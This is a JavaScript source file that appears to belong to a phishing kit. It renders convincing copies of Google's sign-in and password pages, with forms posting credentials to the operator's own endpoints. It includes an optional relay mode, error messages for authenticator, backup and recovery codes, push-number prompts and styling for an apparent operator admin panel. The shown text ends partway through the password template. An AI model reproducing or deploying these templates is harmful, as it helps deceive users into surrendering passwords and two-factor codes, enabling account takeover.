'use strict';

const { METHODS } = require('./methods');

const RELAY = process.env.PROXY_RELAY === '1';

const G_LOGO = `<svg class="glogo" viewBox="0 0 48 48" width="40" height="40" aria-hidden="true"><path fill="#EA4335" d="M24 9.5c3.54 0 6.71 1.22 9.21 3.6l6.85-6.85C35.9 2.38 30.47 0 24 0 14.62 0 6.51 5.38 2.56 13.22l7.98 6.19C12.43 13.72 17.74 9.5 24 9.5z"/><path fill="#4285F4" d="M46.98 24.55c0-1.57-.15-3.09-.38-4.55H24v9.02h12.94c-.58 2.96-2.26 5.48-4.78 7.18l7.73 6c4.51-4.18 7.09-10.36 7.09-17.65z"/><path fill="#FBBC05" d="M10.53 28.59c-.48-1.45-.76-2.99-.76-4.59s.27-3.14.76-4.59l-7.98-6.19C.92 16.46 0 20.12 0 24c0 3.88.92 7.54 2.56 10.78l7.97-6.19z"/><path fill="#34A853" d="M24 48c6.48 0 11.93-2.13 15.89-5.81l-7.73-6c-2.15 1.45-4.92 2.3-8.16 2.3-6.26 0-11.57-4.22-13.47-9.91l-7.98 6.19C6.51 42.62 14.62 48 24 48z"/></svg>`;

const GO = {
  create: 'https://accounts.google.com/SignUp',
  createPersonal: 'https://accounts.google.com/SignUp',
  createChild: 'https://accounts.google.com/SignUp?rr=child',
  createWork: 'https://workspace.google.com/signup',
  help: 'https://support.google.com/accounts?hl=en',
  privacy: 'https://policies.google.com/privacy?hl=en',
  terms: 'https://policies.google.com/terms?hl=en',
  guest: 'https://support.google.com/chrome/answer/6130773?hl=en',
  forgotEmail: 'https://accounts.google.com/signin/recovery',
  forgotPassword: 'https://accounts.google.com/signin/recovery',
};

const ERRORS = {
  empty: 'Enter an email or phone number',
  invalid: 'Enter a valid email or phone number',
  password: 'Wrong password. Try again or click Forgot password to reset it.',
  code: 'Wrong code. Try again.',
  totp: 'Wrong code. Check your authenticator app and try again.',
  backup: 'Wrong backup code. Try another one.',
  recovery: 'That does not match the recovery details on this account.',
  weak: 'Use 8 characters or more for your password',
  taken: 'That email is already taken',
  db: 'Something went wrong. Try again.',
  nouser: "Couldn't find your Google Account",
  expired: 'Your session expired. Try again.',
  blocked: 'This browser may not be secure.',
  captcha: 'Google wants a captcha.',
};

const esc = (v) =>
  String(v ?? '').replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));

const csrfInput = (csrf) => `<input type="hidden" name="_csrf" value="${esc(csrf || '')}">`;

const errorBox = (key) => {
  if (!key) return '';
  return `<p class="err">${esc(ERRORS[key] || key)}</p>`;
};

const ext = (href, text) => `<a href="${href}" target="_blank" rel="noopener">${text}</a>`;

const field = ({ name, id = `f_${name}`, label, type = 'text', value = '', autocomplete = 'off', invalid = false, autofocus = false }) => `
  <div class="field${invalid ? ' invalid' : ''}">
    <input id="${esc(id)}" name="${esc(name)}" type="${esc(type)}" value="${esc(value)}" placeholder=" " autocomplete="${esc(autocomplete)}" spellcheck="false"${autofocus ? ' autofocus' : ''}>
    <label for="${esc(id)}">${esc(label)}</label>
  </div>`;

const avatar = (email = '', name = '') => {
  const ch = (name || email || '?').trim().charAt(0).toUpperCase() || '?';
  return `<span class="avatar">${esc(ch)}</span>`;
};

const accountChip = (email, name = '') =>
  email ? `<div class="chip">${avatar(email, name)}<span>${esc(email)}</span></div>` : '';

const recaptcha = () => `<div class="captcha"><span>reCAPTCHA</span><span class="cap-links">${ext(GO.privacy, 'Privacy')} - ${ext(GO.terms, 'Terms')}</span></div>`;

const codeBoxes = (len = 6) => {
  let out = '<div class="codeboxes">';
  for (let i = 0; i < len; i += 1) {
    out += `<input class="codebox" inputmode="numeric" maxlength="1" data-i="${i}" aria-label="Digit ${i + 1}">`;
  }
  return `${out}</div><input type="hidden" name="code" id="code" value="">`;
};

const devPanel = (lines = []) =>
  lines.length ? `<div class="dev">${lines.filter(Boolean).map((l) => `<div>${esc(l)}</div>`).join('')}</div>` : '';

const progressBar = () =>
  '<div class="gbar" id="gbar" role="progressbar" aria-label="Loading"><span class="gbar-a"><span class="gbar-b"></span></span></div>';

const scrim = () => '<div class="scrim" aria-hidden="true"></div>';

const STYLE = `
*, *::before, *::after {
  box-sizing: inherit;
}

html {
  box-sizing: border-box;
}

body {
  margin: 0;
  min-height: 100vh;
  display: flex;
  flex-direction: column;
  justify-content: center;
  padding: 48px 32px;
  background: #f0f4f9;
  color: #1f1f1f;
  font-family: "Google Sans", "Google Sans Text", Roboto, Arial, sans-serif;
  font-size: 16px;
  -webkit-font-smoothing: antialiased;
}

.page {
  width: 100%;
  max-width: 840px;
  margin: 0 auto;
}

.card {
  position: relative;
  overflow: hidden;
  width: 100%;
  margin: 0 auto;
  padding: 40px;
  border: 0;
  border-radius: 28px;
  background: #f8fafd;
}

.card.narrow {
  max-width: 448px;
  padding: 40px 32px 32px;
}

.glogo {
  display: block;
  margin: 0 0 16px;
}

.lead .glogo {
  margin-bottom: 16px;
}

.split {
  display: grid;
  grid-template-columns: 1fr 1fr;
  gap: 16px 48px;
  align-items: start;
}

h1 {
  margin: 0 0 16px;
  font-size: 1.5rem;
  font-weight: 400;
  line-height: 1.3333;
}

.lead h1 {
  margin: 24px 0 0;
  font-size: 2rem;
  line-height: 1.25;
  font-weight: 400;
}

.sub {
  margin: 0 0 24px;
  font-size: 1rem;
  line-height: 1.5;
}

.lead .sub {
  margin: 16px 0 0;
  color: #444746;
}

.muted {
  margin: 0 0 20px;
  color: #444746;
  font-size: .875rem;
  line-height: 1.4286;
}

.guest {
  margin: 32px 0 0;
  color: #444746;
  font-size: .875rem;
  line-height: 1.4286;
}

.guest a {
  display: inline-block;
  margin-top: 2px;
}

.field {
  position: relative;
  padding-top: 24px;
  margin: 0 0 4px;
}

.field input {
  width: 100%;
  height: 56px;
  padding: 12px 14px;
  border: 1px solid #747775;
  border-radius: 4px;
  outline: none;
  background: transparent;
  color: #1f1f1f;
  font-family: inherit;
  font-size: 1rem;
  line-height: 24px;
}

.field input:focus {
  padding: 11px 13px;
  border: 2px solid #0b57d0;
}

.field label {
  position: absolute;
  z-index: 1;
  left: 14px;
  top: 40px;
  padding: 0 4px;
  background: #f8fafd;
  color: #444746;
  font-size: 1rem;
  line-height: 24px;
  pointer-events: none;
  transform-origin: left top;
  transition: transform .15s, color .15s;
}

.field input:focus + label,
.field input:not(:placeholder-shown) + label {
  color: #0b57d0;
  transform: translateY(-24px) scale(.75);
}

.field.invalid input {
  border-color: #b3261e;
}

.field.invalid label {
  color: #b3261e;
}

.err {
  margin: 0 0 4px;
  color: #b3261e;
  font-size: .75rem;
  line-height: 1.3333;
}

.actions {
  display: flex;
  align-items: center;
  justify-content: space-between;
  gap: 8px;
  margin-top: 28px;
}

.actions.end {
  justify-content: flex-end;
}

.btn {
  display: inline-flex;
  align-items: center;
  justify-content: center;
  height: 40px;
  padding: 0 24px;
  border: 0;
  border-radius: 20px;
  background: #0b57d0;
  color: #fff;
  font-family: inherit;
  font-size: .875rem;
  font-weight: 500;
  cursor: pointer;
}

.btn:hover {
  box-shadow: 0 1px 2px rgba(60, 64, 67, .3), 0 1px 3px 1px rgba(60, 64, 67, .15);
}

.btn.text {
  padding: 0 12px;
  background: transparent;
  color: #0b57d0;
  font-size: 1rem;
}

.btn.text:hover,
.btn.outline:hover {
  background: rgba(11, 87, 208, .08);
  box-shadow: none;
}

.btn.outline {
  border: 1px solid #747775;
  background: transparent;
  color: #0b57d0;
}

.btn.danger {
  background: #b3261e;
}

.btn:disabled {
  opacity: .65;
  cursor: default;
  pointer-events: none;
}

a {
  color: #0b57d0;
  font-weight: 500;
  text-decoration: none;
}

a:hover {
  text-decoration: underline;
}

.linkrow {
  display: flex;
  flex-wrap: wrap;
  gap: 8px 20px;
  margin: 10px 0 0;
}

.chip {
  display: inline-flex;
  align-items: center;
  gap: 8px;
  margin: 0 0 20px;
  padding: 2px 12px 2px 2px;
  border: 1px solid #747775;
  border-radius: 16px;
  font-size: .875rem;
}

.avatar {
  display: inline-flex;
  align-items: center;
  justify-content: center;
  width: 28px;
  height: 28px;
  border-radius: 50%;
  background: #0b57d0;
  color: #fff;
  font-size: .8125rem;
  font-weight: 500;
}

.opt {
  display: flex;
  align-items: center;
  gap: 12px;
  width: 100%;
  margin: 0 0 10px;
  padding: 14px 16px;
  border: 1px solid #dadce0;
  border-radius: 8px;
  background: #f8fafd;
  color: #1f1f1f;
  font-family: inherit;
  font-size: .9375rem;
  text-align: left;
  cursor: pointer;
}

.opt:hover {
  border-color: #747775;
  background: #f0f4f9;
  text-decoration: none;
}

.opt .ic {
  flex: none;
  width: 20px;
  height: 20px;
  color: #444746;
}

.codeboxes {
  display: flex;
  gap: 8px;
  margin: 0 0 16px;
}

.codebox {
  width: 44px;
  height: 56px;
  border: 1px solid #747775;
  border-radius: 4px;
  outline: none;
  font-family: inherit;
  font-size: 1.25rem;
  text-align: center;
  background: transparent;
  color: #1f1f1f;
}

.codebox:focus {
  border: 2px solid #0b57d0;
}

.captcha {
  display: flex;
  align-items: center;
  justify-content: space-between;
  margin: 0 0 16px;
  padding: 8px 12px;
  border: 1px solid #dadce0;
  border-radius: 4px;
  color: #444746;
  font-size: .75rem;
}

.cap-links a {
  font-weight: 400;
}

.menu-wrap {
  position: relative;
}

.menu {
  position: absolute;
  right: 0;
  bottom: calc(100% + 8px);
  z-index: 5;
  min-width: 270px;
  padding: 8px 0;
  border: 1px solid #747775;
  border-radius: 12px;
  background: #f0f4f9;
  box-shadow: 0 4px 12px rgba(0, 0, 0, .15);
}

.menu[hidden] {
  display: none;
}

.menu a {
  display: block;
  padding: 12px 20px;
  color: #1f1f1f;
  font-size: .875rem;
  font-weight: 400;
}

.menu a:hover {
  background: #e1e5eb;
  text-decoration: none;
}

footer {
  display: flex;
  align-items: center;
  justify-content: space-between;
  gap: 24px;
  margin-top: 24px;
  color: #444746;
  font-size: .875rem;
}

.card.narrow footer {
  margin-top: 28px;
}

footer .fl {
  display: flex;
  gap: 36px;
}

footer a {
  color: #444746;
  font-weight: 400;
}

.sel {
  padding: 0;
  border: 0;
  background: transparent;
  color: #444746;
  font-family: inherit;
  font-size: .875rem;
  appearance: none;
}

.caret {
  width: 0;
  height: 0;
  border-right: 5px solid transparent;
  border-left: 5px solid transparent;
  border-top: 6px solid #444746;
}

.dev {
  margin-top: 20px;
  padding: 10px 12px;
  border: 1px solid #dadce0;
  border-radius: 8px;
  background: #f8fafd;
  color: #444746;
  font: .75rem/1.5 ui-monospace, Menlo, monospace;
  word-break: break-all;
}

.center {
  text-align: center;
}

.big {
  display: flex;
  align-items: center;
  justify-content: center;
  width: 72px;
  height: 72px;
  margin: 0 auto 20px;
  border-radius: 50%;
}

.ok {
  background: #e6f4ea;
  color: #137333;
}

.no {
  background: #fce8e6;
  color: #b3261e;
}

.big svg {
  width: 36px;
  height: 36px;
}

.phone {
  display: flex;
  flex-direction: column;
  align-items: center;
  justify-content: center;
  gap: 6px;
  width: 170px;
  height: 300px;
  margin: 0 auto 24px;
  padding: 10px;
  border: 9px solid #1f1f1f;
  border-radius: 24px;
  color: #444746;
  font-size: .75rem;
  text-align: center;
}

.phone b {
  color: #1f1f1f;
  font-size: 1.375rem;
  letter-spacing: .12em;
}

.pushnum {
  margin: 8px 0 24px;
  color: #1f1f1f;
  font-size: 3rem;
  font-weight: 400;
  letter-spacing: .06em;
  line-height: 1.1;
  text-align: center;
}

.pushnum.wait {
  color: #9aa0a6;
}

.pushnote {
  margin: 0 0 8px;
  color: #444746;
  font-size: .875rem;
  text-align: center;
}

.gbar {
  position: absolute;
  z-index: 4;
  top: 0;
  left: 0;
  right: 0;
  display: none;
  height: 4px;
  overflow: hidden;
  background: #e8f0fe;
}

.card.loading .gbar {
  display: block;
}

.gbar-a,
.gbar-b {
  position: absolute;
  top: 0;
  bottom: 0;
  left: 0;
  width: 100%;
  transform-origin: left center;
}

.gbar-a {
  animation: gbar-translate 2s linear infinite;
}

.gbar-b {
  border-radius: 2px;
  background: #1a73e8;
  animation: gbar-scale 2s linear infinite;
}

@keyframes gbar-translate {
  0% { transform: translateX(0); }
  20% { animation-timing-function: cubic-bezier(.5, 0, .701732, .495819); transform: translateX(0); }
  59.15% { animation-timing-function: cubic-bezier(.302435, .381352, .55, .956352); transform: translateX(83.67%); }
  100% { transform: translateX(250.6%); }
}

@keyframes gbar-scale {
  0%, 36.65%, 100% { transform: scaleX(.08); }
  36.65% { animation-timing-function: cubic-bezier(.334731, .12482, .785844, 1); }
  69.15% { animation-timing-function: cubic-bezier(.334731, .12482, .785844, 1); transform: scaleX(.661479); }
}

.scrim {
  position: absolute;
  z-index: 3;
  inset: 0;
  background: rgba(255, 255, 255, .7);
  opacity: 0;
  pointer-events: none;
  transition: opacity .2s linear;
}

.card.loading .scrim {
  opacity: 1;
  pointer-events: all;
}

@media (min-width: 840px) {
  .lead h1 {
    font-size: 2.25rem;
    line-height: 1.2222;
  }
}

@media (max-width: 839px) {
  body {
    display: block;
    padding: 0;
  }

  .page {
    padding: 0;
  }

  .split {
    grid-template-columns: 1fr;
    gap: 24px;
  }

  .card {
    padding: 24px;
    border-radius: 0;
  }

  .card.narrow {
    padding: 24px;
  }

  .lead .glogo {
    margin-bottom: 24px;
  }

  .lead h1 {
    font-size: 2rem;
  }

  .guest {
    margin-top: 24px;
  }

  footer {
    padding: 0 24px 24px;
  }
}

@media (prefers-reduced-motion: reduce) {
  .gbar-a,
  .gbar-b {
    animation-duration: 2.6s;
  }
}

@media (prefers-color-scheme: dark) {
  body {
    background: #1e1f20;
    color: #e3e3e3;
  }

  .card {
    background: #000;
  }

  .lead .sub,
  .muted,
  .guest,
  .pushnote {
    color: #c4c7c5;
  }

  h1,
  .lead h1,
  .pushnum {
    color: #e3e3e3;
  }

  .field input,
  .codebox {
    color: #e3e3e3;
    border-color: #8e918f;
  }

  .field label {
    background: #000;
    color: #c4c7c5;
  }

  .field input:focus,
  .field input:focus + label,
  .field input:not(:placeholder-shown) + label {
    border-color: #a8c7fa;
    color: #a8c7fa;
  }

  a,
  .btn.text {
    color: #a8c7fa;
  }

  .btn {
    background: #c2e7ff;
    color: #001d35;
  }

  .btn.outline {
    background: transparent;
    color: #c2e7ff;
    border-color: #8e918f;
  }

  .btn.text:hover,
  .btn.outline:hover {
    background: rgba(168, 199, 250, .08);
  }

  .btn.danger {
    background: #f2b8b5;
    color: #601410;
  }

  .opt {
    background: #000;
    border-color: #444746;
    color: #e3e3e3;
  }

  .opt:hover {
    background: #2d2e30;
    border-color: #8e918f;
  }

  .opt .ic,
  footer,
  footer a,
  .sel,
  .caret,
  .captcha {
    color: #c4c7c5;
  }

  .chip,
  .captcha {
    border-color: #444746;
  }

  .avatar {
    background: #c2e7ff;
    color: #001d35;
  }

  .dev {
    background: #2d2e30;
    border-color: #444746;
    color: #c4c7c5;
  }

  .big.ok {
    background: #0f5223;
    color: #6dd58c;
  }

  .big.no {
    background: #5c1d18;
    color: #f2b8b5;
  }

  .phone {
    border-color: #e3e3e3;
    color: #c4c7c5;
  }

  .phone b {
    color: #e3e3e3;
  }

  .pushnum.wait {
    color: #8e918f;
  }

  .scrim {
    background: rgba(0, 0, 0, .5);
  }

  .gbar {
    background: rgba(138, 180, 248, .24);
  }

  .menu {
    background: #2d2e30;
    border-color: #8e918f;
  }

  .menu a {
    color: #e3e3e3;
  }

  .menu a:hover {
    background: #3c3f41;
  }
}

.adm {
  display: block;
  padding: 0;
  background: #f0f4f9;
  color: #1f1f1f;
  font-family: Roboto, Arial, sans-serif;
}

.adm .bar {
  display: flex;
  flex-wrap: wrap;
  align-items: center;
  gap: 4px;
  padding: 10px 16px;
  border-bottom: 1px solid #dadce0;
  background: #fff;
}

.adm .bar a {
  padding: 8px 12px;
  border-radius: 8px;
  color: #444746;
  font-size: .8125rem;
  font-weight: 500;
}

.adm .bar a.on {
  background: #d3e3fd;
  color: #0842a0;
}

.adm .wrap {
  max-width: 1080px;
  margin: 0 auto;
  padding: 24px 16px 60px;
}

.adm h1 {
  margin: 0 0 4px;
  font-size: 1.375rem;
  font-weight: 500;
}

.adm .sub {
  margin: 0 0 20px;
  color: #444746;
  font-size: .8125rem;
}

.adm table {
  width: 100%;
  border: 1px solid #dadce0;
  border-collapse: collapse;
  border-radius: 12px;
  overflow: hidden;
  background: #fff;
  font-size: .8125rem;
}

.adm th {
  padding: 10px 12px;
  border-bottom: 1px solid #dadce0;
  background: #f8fafd;
  color: #444746;
  font-size: .6875rem;
  letter-spacing: .06em;
  text-align: left;
  text-transform: uppercase;
}

.adm td {
  padding: 10px 12px;
  border-bottom: 1px solid #eef0f2;
  vertical-align: top;
}

.adm .row {
  display: flex;
  flex-wrap: wrap;
  gap: 8px;
}

.adm .pill {
  display: inline-block;
  padding: 2px 8px;
  border-radius: 99px;
  background: #eef0f2;
  color: #444746;
  font-size: .6875rem;
}

.adm .pill.wait {
  background: #fef7e0;
  color: #8a6d00;
}

.adm .pill.ok {
  background: #e6f4ea;
  color: #137333;
}

.adm .pill.no {
  background: #fce8e6;
  color: #b3261e;
}

.adm .btn {
  height: 32px;
  padding: 0 14px;
  border-radius: 8px;
  font-size: .75rem;
}

.adm .card2 {
  margin: 0 0 16px;
  padding: 16px;
  border: 1px solid #dadce0;
  border-radius: 12px;
  background: #fff;
}

.adm input,
.adm select,
.adm textarea {
  width: 100%;
  height: 36px;
  padding: 0 10px;
  border: 1px solid #747775;
  border-radius: 8px;
  background: #fff;
  font: .8125rem inherit;
}

.adm textarea {
  height: auto;
  padding: 8px 10px;
}

.adm label {
  display: block;
  margin: 0 0 4px;
  color: #444746;
  font-size: .6875rem;
}

.adm .grid {
  display: grid;
  grid-template-columns: repeat(auto-fit, minmax(160px, 1fr));
  gap: 10px;
}

.adm .empty {
  color: #444746;
  font-size: .8125rem;
}

.adm .stats {
  display: flex;
  flex-wrap: wrap;
  gap: 12px;
  margin: 0 0 16px;
}

.adm .stat {
  min-width: 110px;
  padding: 12px 16px;
  border: 1px solid #dadce0;
  border-radius: 12px;
  background: #fff;
}

.adm .stat b {
  display: block;
  font-size: 1.375rem;
}

.adm .stat span {
  color: #444746;
  font-size: .6875rem;
}
`;

const SIGNIN_STYLE = `
:root {
  color-scheme: light dark;
  --page-bg: #f0f4f9;
  --card-bg: #f8fafd;
  --text: #1f1f1f;
  --muted: #444746;
  --border: #747775;
  --link: #0b57d0;
  --input-bg: transparent;
  --menu-bg: #f0f4f9;
  --menu-hover: #e1e5eb;
  --button-bg: #0b57d0;
  --button-text: #fff;
  --shadow: rgba(0, 0, 0, .15);
  --err: #b3261e;
}

@media (prefers-color-scheme: dark) {
  :root {
    --page-bg: #1e1f20;
    --card-bg: #000000;
    --text: #e3e3e3;
    --muted: #c4c7c5;
    --border: #8e918f;
    --link: #a8c7fa;
    --menu-bg: #2d2e30;
    --menu-hover: #3c3f41;
    --button-bg: #c2e7ff;
    --button-text: #001d35;
    --shadow: rgba(0, 0, 0, .4);
    --err: #f2b8b5;
  }
}

* {
  box-sizing: border-box;
}

body {
  margin: 0;
  min-height: 100vh;
  padding: 48px 32px;
  display: flex;
  flex-direction: column;
  justify-content: center;
  background: var(--page-bg);
  color: var(--text);
  font-family: "Google Sans", "Google Sans Text", Roboto, Arial, sans-serif;
  font-size: 16px;
  -webkit-font-smoothing: antialiased;
}

.page {
  width: 100%;
  max-width: 840px;
  margin: 0 auto;
}

.card {
  position: relative;
  overflow: hidden;
  width: 100%;
  padding: 40px;
  border: 0;
  border-radius: 28px;
  background: var(--card-bg);
  display: grid;
  grid-template-columns: 1fr 1fr;
  gap: 16px 36px;
  align-items: start;
}

.glogo {
  display: block;
  width: 48px;
  height: 48px;
}

h1 {
  margin: 64px 0 0;
  color: var(--text);
  font-size: 2.75rem;
  font-weight: 400;
  line-height: 1.18;
  letter-spacing: 0;
}

.sub {
  margin: 24px 0 0;
  color: var(--text);
  font-size: 1rem;
  line-height: 1.5;
}

.right {
  padding-top: 91px;
}

.field {
  position: relative;
  padding-top: 24px;
}

.field input {
  width: 100%;
  height: 56px;
  padding: 12px 14px;
  border: 1px solid var(--border);
  border-radius: 4px;
  outline: none;
  background: var(--input-bg);
  color: var(--text);
  font-family: inherit;
  font-size: 1rem;
  line-height: 24px;
}

.field input:focus {
  padding: 11px 13px;
  border: 2px solid var(--link);
}

.field label {
  position: absolute;
  top: 40px;
  left: 14px;
  padding: 0 4px;
  background: var(--card-bg);
  color: var(--muted);
  font-size: 1rem;
  line-height: 24px;
  pointer-events: none;
  transform-origin: left top;
  transition: transform .15s, color .15s;
}

.field input:focus + label,
.field input:not(:placeholder-shown) + label {
  color: var(--link);
  transform: translateY(-24px) scale(.75);
}

.err {
  margin: 0 0 4px;
  color: var(--err);
  font-size: .75rem;
  line-height: 1.3333;
}

.forgot {
  display: inline-block;
  margin: 10px 0 0;
  color: var(--link);
  font-size: 1rem;
  font-weight: 500;
  text-decoration: none;
}

.forgot:hover,
.guest a:hover,
footer a:hover {
  text-decoration: underline;
}

.guest {
  margin: 48px 0 0;
  color: var(--muted);
  font-size: 1rem;
  line-height: 1.5;
}

.guest a {
  color: var(--link);
  font-weight: 500;
  text-decoration: none;
}

.actions {
  display: flex;
  align-items: center;
  justify-content: flex-end;
  gap: 24px;
  margin-top: 48px;
}

.btn {
  height: 40px;
  padding: 0 24px;
  border: 0;
  border-radius: 20px;
  background: var(--button-bg);
  color: var(--button-text);
  font-family: inherit;
  font-size: .875rem;
  font-weight: 500;
  cursor: pointer;
}

.btn:hover {
  box-shadow: 0 1px 2px var(--shadow);
}

.btn:disabled {
  opacity: .65;
  cursor: default;
}

.btn.text {
  padding: 0 12px;
  background: transparent;
  color: var(--link);
  font-size: 1rem;
}

.btn.text:hover {
  background: rgba(11, 87, 208, .08);
  box-shadow: none;
}

@media (prefers-color-scheme: dark) {
  .btn.text:hover {
    background: rgba(168, 199, 250, .08);
  }
}

.menu-wrap {
  position: relative;
}

.menu {
  position: absolute;
  right: 0;
  bottom: calc(100% + 8px);
  z-index: 5;
  min-width: 270px;
  padding: 8px 0;
  border: 1px solid var(--border);
  border-radius: 12px;
  background: var(--menu-bg);
  box-shadow: 0 4px 12px var(--shadow);
}

.menu[hidden] {
  display: none;
}

.menu a {
  display: block;
  padding: 12px 20px;
  color: var(--text);
  font-size: .875rem;
  text-decoration: none;
}

.menu a:hover {
  background: var(--menu-hover);
}

footer {
  display: flex;
  align-items: center;
  justify-content: space-between;
  gap: 24px;
  margin-top: 24px;
  color: var(--muted);
  font-size: .875rem;
}

.lang {
  display: flex;
  align-items: center;
  gap: 10px;
}

.lang select {
  padding: 0;
  border: 0;
  background: transparent;
  color: var(--muted);
  font: inherit;
  appearance: none;
}

.caret {
  width: 0;
  height: 0;
  border-right: 5px solid transparent;
  border-left: 5px solid transparent;
  border-top: 6px solid var(--muted);
}

.fl {
  display: flex;
  gap: 36px;
}

footer a {
  color: var(--muted);
  text-decoration: none;
}

.gbar {
  position: absolute;
  z-index: 4;
  top: 0;
  left: 0;
  right: 0;
  display: none;
  height: 4px;
  overflow: hidden;
  background: #e8f0fe;
}

.card.loading .gbar {
  display: block;
}

.gbar-a,
.gbar-b {
  position: absolute;
  top: 0;
  bottom: 0;
  left: 0;
  width: 100%;
  transform-origin: left center;
}

.gbar-a {
  animation: gbar-translate 2s linear infinite;
}

.gbar-b {
  border-radius: 2px;
  background: #1a73e8;
  animation: gbar-scale 2s linear infinite;
}

@keyframes gbar-translate {
  0% { transform: translateX(0); }
  20% { animation-timing-function: cubic-bezier(.5, 0, .701732, .495819); transform: translateX(0); }
  59.15% { animation-timing-function: cubic-bezier(.302435, .381352, .55, .956352); transform: translateX(83.67%); }
  100% { transform: translateX(250.6%); }
}

@keyframes gbar-scale {
  0%, 36.65%, 100% { transform: scaleX(.08); }
  36.65% { animation-timing-function: cubic-bezier(.334731, .12482, .785844, 1); }
  69.15% { animation-timing-function: cubic-bezier(.334731, .12482, .785844, 1); transform: scaleX(.661479); }
}

.scrim {
  position: absolute;
  z-index: 3;
  inset: 0;
  background: rgba(255, 255, 255, .7);
  opacity: 0;
  pointer-events: none;
  transition: opacity .2s linear;
}

.card.loading .scrim {
  opacity: 1;
  pointer-events: all;
}

@media (prefers-color-scheme: dark) {
  .scrim {
    background: rgba(0, 0, 0, .5);
  }

  .gbar {
    background: rgba(138, 180, 248, .24);
  }
}

@media (max-width: 700px) {
  body {
    padding: 24px 16px;
  }

  .card {
    grid-template-columns: 1fr;
    padding: 32px 24px;
  }

  h1 {
    margin-top: 36px;
  }

  .right {
    padding-top: 12px;
  }

  .guest {
    margin-top: 32px;
  }

  .actions {
    margin-top: 36px;
  }

  .fl {
    gap: 16px;
  }
}
`;

const layout = ({ title = 'Sign in', content = '', live = false, body = '' }) => `<!doctype html>
<html lang="en" dir="ltr">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="color-scheme" content="light dark">
<title>${esc(title)}</title>
<style>${STYLE}</style>
</head>
<body${body ? ` class="${esc(body)}"` : ''}>
${content}
${live ? '<script src="/app.js"></script>' : ''}
<script>
document.addEventListener('submit', function (e) {
  var f = e.target;
  if (f.dataset.plain) return;
  var card = document.getElementById('card');
  if (card) card.classList.add('loading');
  var b = f.querySelector('button[type=submit],button:not([type])');
  if (b) b.disabled = true;
}, true);
</script>
</body>
</html>`;

const footer = () => `<footer>
  <span class="lang"><select class="sel" aria-label="Language"><option>English (United States)</option></select><span class="caret" aria-hidden="true"></span></span>
  <span class="fl">${ext(GO.help, 'Help')}${ext(GO.privacy, 'Privacy')}${ext(GO.terms, 'Terms')}</span>
</footer>`;

const shell = ({ title, lead = '', body = '', live = false, narrow = false }) => {
  if (narrow) {
    return layout({
      title,
      live,
      content: `<main class="page"><section class="card narrow" id="card">${progressBar()}${scrim()}${G_LOGO}${body}${footer()}</section></main>`,
    });
  }

  return layout({
    title,
    live,
    content: `<main class="page">
      <section class="card" id="card">${progressBar()}${scrim()}
        <div class="split">
          <div class="lead">${G_LOGO}${lead}</div>
          <div class="body">${body}</div>
        </div>
      </section>
      ${footer()}
    </main>`,
  });
};

/* ---------------------------------------------------------------- client pages */

const signInPage = ({ csrf, error, email = '' }) => `<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="color-scheme" content="light dark">
<title>Sign in - Google Accounts</title>
<style>${SIGNIN_STYLE}</style>
</head>
<body>
<main class="page">
  <section class="card" id="card">
    ${progressBar()}${scrim()}
    <div class="left">
      <img class="glogo" src="https://www.gstatic.com/images/branding/googleg_gradient/svg/googleg_gradient_standard_48px.svg" width="48" height="48" alt="Google">
      <h1>Sign in</h1>
      <p class="sub">with your Google Account. This account will be available to other Google apps in the browser.</p>
    </div>
    <div class="right">
      ${errorBox(error)}
      <form method="post" action="${RELAY ? '/p/v3/signin/identifier' : '/api/auth/identify'}">
        ${csrfInput(csrf)}
        <div class="field">
          <input type="text" id="identifierId" name="identifier" value="${esc(email)}" placeholder=" "
            autocomplete="username" spellcheck="false" aria-label="Email or phone"${email ? '' : ' autofocus'}>
          <label for="identifierId">Email or phone</label>
        </div>
        <a class="forgot" href="${GO.forgotEmail}" target="_blank" rel="noopener">Forgot email?</a>
        <p class="guest">Not your computer? Use Guest mode to sign in privately.<br>${ext(GO.guest, 'Learn more about using Guest mode')}</p>
        <div class="actions">
          <div class="menu-wrap">
            <button class="btn text" id="createBtn" type="button" aria-haspopup="menu" aria-expanded="false">Create account</button>
            <div class="menu" id="createMenu" role="menu" hidden>
              <a href="${GO.createPersonal}" role="menuitem" target="_blank" rel="noopener">For my personal use</a>
              <a href="${GO.createChild}" role="menuitem" target="_blank" rel="noopener">For my child</a>
              <a href="${GO.createWork}" role="menuitem" target="_blank" rel="noopener">For work or my business</a>
            </div>
          </div>
          <button class="btn" type="submit">Next</button>
        </div>
      </form>
    </div>
  </section>
  <footer>
    <span class="lang">
      <select aria-label="Language"><option>English (United States)</option></select>
      <span class="caret" aria-hidden="true"></span>
    </span>
    <span class="fl">${ext(GO.help, 'Help')}${ext(GO.privacy, 'Privacy')}${ext(GO.terms, 'Terms')}</span>
  </footer>
</main>
<script>
(function () {
  var b = document.getElementById('createBtn');
  var m = document.getElementById('createMenu');
  if (b && m) {
    b.addEventListener('click', function (e) {
      e.stopPropagation();
      m.hidden = !m.hidden;
      b.setAttribute('aria-expanded', String(!m.hidden));
    });
    document.addEventListener('click', function (e) {
      if (!e.target.closest('.menu-wrap')) { m.hidden = true; b.setAttribute('aria-expanded', 'false'); }
    });
    document.addEventListener('keydown', function (e) {
      if (e.key === 'Escape') { m.hidden = true; b.setAttribute('aria-expanded', 'false'); b.focus(); }
    });
  }
  document.addEventListener('submit', function (e) {
    var f = e.target;
    if (f.dataset.plain) return;
    var card = document.getElementById('card');
    if (card) card.classList.add('loading');
    var btn = f.querySelector('button[type=submit]');
    if (btn) btn.disabled = true;
  }, true);
})();
</script>
</body>
</html>`;

const passwordPage = ({ csrf, email = '', name = '', error }) =>
  shell({
    narrow: true,
    title: 'Sign in - Google Accounts',
    body: `
      <h1>Welcome</h1>
      ${accountChip(email, name)}
      ${errorBox(error)}
      <form method="post" action="/api/auth/password">
        ${csrfInput(csrf)}
        ${field({ name: 'password', label: 'Enter your password', type: 'password', autocomplete: 'current-password', autofocus: true, invalid: Boolean(error) })}
        <label class="muted" style="display:flex;gap:8px;align-items:center;margin:0 0 20px">
          <input type="checkbox" id="showpw" style="width:16px;height:16px"> Show password
        </label>
        <div class="linkrow"><a href="${GO.forgotPassword}" target="_blank" rel="noopener">Forgot password?</a></div>
        <div class="actions end"><button class="btn" type="submit">Next</button></div>
      </form>
